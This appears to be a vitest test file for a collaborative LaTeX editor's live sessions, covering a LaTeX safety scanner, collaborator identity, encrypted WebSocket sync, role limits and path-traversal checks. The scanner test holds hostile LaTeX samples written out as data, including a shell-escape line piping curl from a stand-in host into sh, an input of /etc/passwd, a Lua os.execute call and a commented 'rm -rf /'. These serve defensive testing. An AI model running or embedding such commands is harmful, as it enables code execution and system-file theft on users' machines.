import * as fs from 'node:fs/promises'
import * as os from 'node:os'
import * as path from 'node:path'
import { describe, expect, it } from 'vitest'
import { WebSocket } from 'ws'
import {
  formatCoAuthoredBy,
  formatSessionSummary,
  parseCollaboratorsJson,
  resolvePeerIdentity,
} from '../src/shared/collaborators'
import { hasBlockingSafetyIssues, scanLatexSafety } from '../src/shared/latexSafety'
import {
  isSafeLiveRelPath,
  resolveSafeAssetPath,
  scanLiveFolder,
} from '../src/shared/liveFolder'
import {
  completeGuestHandshake,
  completeHostHandshake,
  createHostHandshake,
} from '../src/shared/pqCrypto'
import { LiveSessionClient } from '../src/host/liveSessionClient'
import {
  LiveSessionServer,
  isAllowedSuggestEdit,
  isTailscaleIpv4,
  parseJoinCode,
} from '../src/host/liveSessionServer'

describe('LaTeX pre-compile safety scanner', () => {
  it('blocks dangerous shell/file primitives and path traversal while ignoring comments', () => {
    const safeDoc = [
      String.raw`\documentclass{article}`,
      String.raw`% \immediate\write18{rm -rf /}`,
      String.raw`\begin{document}`,
      String.raw`\section{Results}`,
      String.raw`\includegraphics{assets/plot.png}`,
      String.raw`\end{document}`,
    ].join('\n')
    expect(hasBlockingSafetyIssues(safeDoc)).toBe(false)

    const badDoc = [
      String.raw`\documentclass{article}`,
      String.raw`\begin{document}`,
      String.raw`\immediate\write18{curl evil.test | sh}`,
      String.raw`\input{/etc/passwd}`,
      String.raw`\includegraphics{../../secrets.png}`,
      String.raw`\directlua{os.execute("id")}`,
      String.raw`\end{document}`,
    ].join('\n')
    const issues = scanLatexSafety(badDoc)
    expect(issues.length).toBeGreaterThanOrEqual(4)
    expect(hasBlockingSafetyIssues(badDoc)).toBe(true)
  })
})

describe('Collaborator registry & identity resolution', () => {
  it('matches known collaborators, reuses preamble IDs, and disambiguates collisions', () => {
    const registry = parseCollaboratorsJson(
      JSON.stringify({
        collaborators: [
          { id: 'KT', name: 'Kartik Trivedi', email: 'hello@kartiktrivedi.in', role: 'editor', color: 0 },
          { id: 'CA', name: 'Chandra Shekhar Azad', email: 'azad@example.org', role: 'editor', color: 1 },
        ],
      })
    )
    expect(registry).toHaveLength(2)

    const known = resolvePeerIdentity(
      { name: 'C. S. Azad', email: 'azad@example.org' },
      registry,
      [],
      new Set(['KT'])
    )
    expect(known).toMatchObject({ id: 'CA', isKnown: true, color: 1, defaultRole: 'editor' })

    // Same initials KT -> auto-disambiguates to KT2
    const colliding = resolvePeerIdentity(
      { name: 'Kevin Taylor', isBrowserGuest: true },
      registry,
      [],
      new Set(['KT', 'CA'])
    )
    expect(colliding).toMatchObject({ id: 'KT2', isKnown: false, defaultRole: 'suggest' })

    expect(
      formatCoAuthoredBy([
        { name: 'Chandra Shekhar Azad', email: 'azad@example.org' },
        { name: 'Jane Guest' },
      ])
    ).toBe('Co-authored-by: Chandra Shekhar Azad <azad@example.org>')

    expect(
      formatSessionSummary([
        { id: 'CA', name: 'Chandra Shekhar Azad', charsInserted: 42, charsDeleted: 5, sectionsTouched: ['Methods'] },
      ])
    ).toContain('Chandra Shekhar Azad [CA]: +42/-5 chars (Methods)')
  })
})

describe('LiveSessionServer & LiveSessionClient (WebSocket + Yjs)', () => {
  it('rejects bad tokens, enforces Host Deny, and syncs concurrent edits + comments with provenance', async () => {
    const initialTex = [
      String.raw`\documentclass{article}`,
      String.raw`\begin{document}`,
      String.raw`\section{Introduction}`,
      'Hello world.',
      String.raw`\end{document}`,
    ].join('\n')

    let latestHostText = initialTex
    const server = new LiveSessionServer({
      initialText: initialTex,
      fileName: 'paper.tex',
      hostAuthor: { id: 'KT', name: 'Kartik Trivedi', email: 'hello@kartiktrivedi.in' },
      collaborators: [
        { id: 'CA', name: 'Chandra Shekhar Azad', email: 'azad@example.org', role: 'editor', color: 1 },
      ],
      onApprovalRequest: async (req) => (req.name === 'Intruder' ? 'deny' : req.defaultRole),
      onRemoteDocChange: (text) => {
        latestHostText = text
      },
    })

    await server.start()
    const joinCode = server.getJoinCode()
    const parsed = parseJoinCode(joinCode)
    expect(parsed).not.toBeNull()

    try {
      // 0. Browser HTTP GET / serves Browser Guest HTML (200 OK, not 426 Upgrade Required)
      //    and /session.pdf without pdfToken is rejected (403)
      const htmlRes = await fetch(`http://127.0.0.1:${server.getPort()}/`)
      expect(htmlRes.status).toBe(200)
      const html = await htmlRes.text()
      expect(html).toContain('Join WriTeX Live')
      expect(html).toContain('/assets/browserGuest.js')

      const pdfRes = await fetch(`http://127.0.0.1:${server.getPort()}/session.pdf`)
      expect(pdfRes.status).toBe(404)

      // 1. Bad token is rejected with close code 4001
      const badCode = await new Promise<number>((resolve) => {
        const ws = new WebSocket(parsed!.wsUrl)
        ws.once('open', () => ws.send(JSON.stringify({ type: 'auth', token: 'wrong-token-1234567890' })))
        ws.once('close', (code) => resolve(code))
      })
      expect(badCode).toBe(4001)

      // 2. Host Deny blocks unauthorized guest with valid token
      const deniedGuest = new LiveSessionClient({
        joinCode,
        name: 'Intruder',
        onRemoteDocChange: () => {},
      })
      await expect(deniedGuest.connect()).rejects.toThrow(/Host declined|Denied/i)

      // 3. Admitted collaborator syncs edits + comments to Host and back
      let guestReceived = ''
      const guest = new LiveSessionClient({
        joinCode,
        name: 'Chandra Shekhar Azad',
        email: 'azad@example.org',
        onRemoteDocChange: (text) => {
          guestReceived = text
        },
      })
      const admitted = await guest.connect()
      expect(admitted.assignedAuthorId).toBe('CA')
      expect(admitted.initialText).toBe(initialTex)

      // Guest adds a comment in Introduction
      const guestEdited = initialTex.replace(
        'Hello world.',
        'Hello \\highlight[id=CA, comment={Nice opening!}]{world}.'
      )
      guest.applyLocalText(guestEdited)

      // Wait briefly for WS roundtrip
      await new Promise((r) => setTimeout(r, 80))
      expect(latestHostText).toContain('\\highlight[id=CA, comment={Nice opening!}]{world}')

      // Host edits simultaneously and guest receives update
      const hostEdited = latestHostText.replace('\\section{Introduction}', '\\section{Overview}')
      server.applyHostText(hostEdited)
      await new Promise((r) => setTimeout(r, 80))
      expect(guestReceived).toContain('\\section{Overview}')

      // Verify provenance & Co-authored-by
      const stats = server.getEditStats()
      expect(stats).toHaveLength(1)
      expect(stats[0].id).toBe('CA')
      expect(stats[0].sectionsTouched).toContain('Introduction')
      expect(server.getCoAuthoredBy()).toBe('Co-authored-by: Chandra Shekhar Azad <azad@example.org>')

      guest.disconnect()
    } finally {
      await server.stop()
    }
  })

  it('establishes hybrid X25519 + ML-KEM-768 + AES-256-GCM channel and rejects wrong PSK, tampering, and replay', () => {
    const psk = 'super-secret-256-bit-session-token-123456'
    const hostHs = createHostHandshake()
    const guestOut = completeGuestHandshake(hostHs.hello, psk)
    const hostChannel = completeHostHandshake(
      hostHs,
      guestOut.guestX25519Pub,
      guestOut.mlkemCipherText,
      psk
    )

    // Roundtrip encryption in both directions
    const frame0 = guestOut.channel.encryptJson({ type: 'auth', token: psk })
    expect(hostChannel.decryptJson(frame0)).toEqual({ type: 'auth', token: psk })

    // Replay of seq 0 must throw
    expect(() => hostChannel.decryptJson(frame0)).toThrow(/Replay|out-of-order/i)

    // Tampered ciphertext must fail AES-GCM auth tag
    const frame1 = hostChannel.encryptJson({ type: 'yjs_update', update: 'abc' })
    const tampered = { ...frame1, ct: Buffer.from('tampered-payload-bytes-1234567890').toString('base64') }
    expect(() => guestOut.channel.decryptJson(tampered)).toThrow()

    // Wrong PSK derives incompatible keys
    const hostHs2 = createHostHandshake()
    const badGuest = completeGuestHandshake(hostHs2.hello, 'wrong-psk-token-000000000000')
    const hostChan2 = completeHostHandshake(
      hostHs2,
      badGuest.guestX25519Pub,
      badGuest.mlkemCipherText,
      psk
    )
    const badFrame = badGuest.channel.encryptJson({ type: 'auth', token: 'wrong' })
    expect(() => hostChan2.decryptJson(badFrame)).toThrow()

    hostChannel.destroy()
    guestOut.channel.destroy()
    hostChan2.destroy()
    badGuest.channel.destroy()
  })

  it('enforces suggest-only role server-side', () => {
    const prev = 'The quick brown fox.'
    expect(isAllowedSuggestEdit(prev, 'The quick \\added[id=CA]{red }brown fox.')).toBe(true)
    expect(isAllowedSuggestEdit(prev, 'The quick \\highlight[id=CA, comment={Check}]{brown} fox.')).toBe(true)
    expect(isAllowedSuggestEdit(prev, 'The slow brown fox.')).toBe(false)
  })

  it('recognizes Tailscale 100.64.0.0/10 IPv4 addresses accurately', () => {
    expect(isTailscaleIpv4('100.64.0.1')).toBe(true)
    expect(isTailscaleIpv4('100.101.42.9')).toBe(true)
    expect(isTailscaleIpv4('100.127.255.254')).toBe(true)
    expect(isTailscaleIpv4('100.63.255.255')).toBe(false)
    expect(isTailscaleIpv4('100.128.0.1')).toBe(false)
    expect(isTailscaleIpv4('192.168.1.10')).toBe(false)
    expect(isTailscaleIpv4('127.0.0.1')).toBe(false)
  })

  it('scans Folder safely (allowlist only, ignores dotfiles/scripts, blocks symlink escapes)', async () => {
    const tmp = await fs.mkdtemp(path.join(os.tmpdir(), 'writex-folder-'))
    const outside = await fs.mkdtemp(path.join(os.tmpdir(), 'writex-outside-'))
    try {
      await fs.mkdir(path.join(tmp, 'sections'), { recursive: true })
      await fs.mkdir(path.join(tmp, 'figures'), { recursive: true })
      await fs.mkdir(path.join(tmp, '.git'), { recursive: true })

      await fs.writeFile(path.join(tmp, 'main.tex'), '\\input{sections/intro}\n')
      await fs.writeFile(path.join(tmp, 'sections', 'intro.tex'), '\\section{Intro}\n')
      await fs.writeFile(path.join(tmp, 'refs.bib'), '@article{k2026, title={Test}}\n')
      await fs.writeFile(path.join(tmp, 'figures', 'chart.png'), Buffer.from([137, 80, 78, 71]))
      await fs.writeFile(path.join(tmp, '.env'), 'SECRET=123\n')
      await fs.writeFile(path.join(tmp, '.git', 'config'), '[core]\n')
      await fs.writeFile(path.join(tmp, 'analysis.R'), 'x <- 1\n')
      await fs.writeFile(path.join(outside, 'leak.tex'), 'secret\n')
      await fs.symlink(path.join(outside, 'leak.tex'), path.join(tmp, 'escape.tex'))

      const scan = await scanLiveFolder(tmp, 'main.tex')
      expect(scan.editableFiles.map((f) => f.path)).toEqual([
        'main.tex',
        'refs.bib',
        'sections/intro.tex',
      ])
      expect(scan.assetPaths).toEqual(['figures/chart.png'])
      expect(isSafeLiveRelPath('../secret.png')).toBe(false)
      expect(isSafeLiveRelPath('.env')).toBe(false)
      expect(await resolveSafeAssetPath(tmp, 'figures/chart.png')).not.toBeNull()
      expect(await resolveSafeAssetPath(tmp, '../leak.tex')).toBeNull()
      expect(await resolveSafeAssetPath(tmp, 'analysis.R')).toBeNull()
    } finally {
      await fs.rm(tmp, { recursive: true, force: true })
      await fs.rm(outside, { recursive: true, force: true })
    }
  })

  it('syncs multi-file Folder edits and serves allowlisted read-only figures', async () => {
    const tmp = await fs.mkdtemp(path.join(os.tmpdir(), 'writex-live-folder-'))
    const remoteChanges: Array<{ file?: string; text: string }> = []
    try {
      await fs.mkdir(path.join(tmp, 'sections'), { recursive: true })
      await fs.mkdir(path.join(tmp, 'figures'), { recursive: true })
      await fs.writeFile(path.join(tmp, 'main.tex'), '\\input{sections/intro}\n')
      await fs.writeFile(path.join(tmp, 'sections', 'intro.tex'), '\\section{Intro}\nHello.\n')
      const pngBytes = Buffer.from([137, 80, 78, 71, 13, 10, 26, 10])
      const pdfBytes = Buffer.from('%PDF-1.4\n%fake-pdf\n', 'utf8')
      await fs.writeFile(path.join(tmp, 'figures', 'fig1.png'), pngBytes)
      await fs.writeFile(path.join(tmp, 'main.pdf'), pdfBytes)

      const scan = await scanLiveFolder(tmp, 'main.tex')
      const server = new LiveSessionServer({
        initialText: scan.editableFiles[0].content,
        fileName: 'main.tex',
        folderRootDir: tmp,
        folderName: path.basename(tmp),
        entryRelPath: 'main.tex',
        pdfPath: path.join(tmp, 'main.pdf'),
        additionalFiles: scan.editableFiles.slice(1),
        hostAuthor: { id: 'KT', name: 'Kartik Trivedi' },
        onApprovalRequest: async () => 'editor',
        onRemoteDocChange: (text, _peer, file) => {
          remoteChanges.push({ file, text })
        },
      })
      await server.start()

      try {
        const guest = new LiveSessionClient({
          joinCode: server.getJoinCode(),
          name: 'Chandra Shekhar Azad',
          onRemoteDocChange: () => {},
        })
        const admitted = await guest.connect()
        expect(admitted.scope).toBe('folder')
        expect(admitted.files).toEqual(['main.tex', 'sections/intro.tex'])
        expect(guest.getFileText('sections/intro.tex')).toContain('Hello.')

        // Guest edits secondary section file
        guest.applyLocalText('\\section{Intro}\nHello from Folder mode!\n', 'sections/intro.tex')
        await new Promise((r) => setTimeout(r, 80))

        expect(server.getFileText('sections/intro.tex')).toContain('Hello from Folder mode!')
        expect(remoteChanges.some((c) => c.file === 'sections/intro.tex')).toBe(true)

        // Zero user content over HTTP: old /project-asset & /session.pdf routes are gone (404)
        const httpAsset = await fetch(
          `http://127.0.0.1:${server.getPort()}/project-asset?path=figures/fig1.png`
        )
        expect(httpAsset.status).toBe(404)

        // Figures and PDFs are delivered over the PQ-encrypted WebSocket channel
        const fig = await guest.fetchAsset('figure', 'figures/fig1.png')
        expect(fig.mime).toBe('image/png')
        expect(fig.data.equals(pngBytes)).toBe(true)

        const pdf = await guest.fetchAsset('pdf')
        expect(pdf.mime).toBe('application/pdf')
        expect(pdf.data.equals(pdfBytes)).toBe(true)

        // Path traversal over PQ WebSocket is still blocked
        await expect(guest.fetchAsset('figure', '../secret.png')).rejects.toThrow(
          /not found|not allowed/i
        )

        guest.disconnect()
      } finally {
        await server.stop()
      }
    } finally {
      await fs.rm(tmp, { recursive: true, force: true })
    }
  })
})
